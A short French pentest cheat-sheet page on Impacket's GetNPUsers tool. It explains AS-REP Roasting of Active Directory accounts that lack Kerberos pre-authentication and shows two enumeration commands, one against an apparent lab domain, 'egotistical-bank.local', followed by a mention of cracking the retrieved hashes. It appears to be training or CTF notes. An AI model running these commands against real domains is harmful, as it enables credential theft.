---
icon: ticket
---

# impacket-GetNPUsers - Outil

### impacket-GetNPUsers

> Cet outil, également issu de la suite **Impacket**, est utilisé pour énumérer les comptes Active Directory configurés pour ne pas nécessiter de pré-authentification Kerberos. Ces comptes sont vulnérables à une attaque appelée **AS-REP Roasting**.

Exemple :

```bash
impacket-GetNPUsers domain.local/ -no-pass -usersfile users.txt
```

* Cette commande énumère les utilisateurs valides dans le domaine `egotistical-bank.local` en vérifiant ceux pour lesquels la pré-authentification n'est pas requise. Les résultats peuvent ensuite être utilisés pour tenter de cracker les hash récupérés.

```bash
impacket-GetNPUsers egotistical-bank.local/ -no-pass -usersfile users.txt
```

<figure><img src="../../.gitbook/assets/image (1601).png" alt=""><figcaption></figcaption></figure>
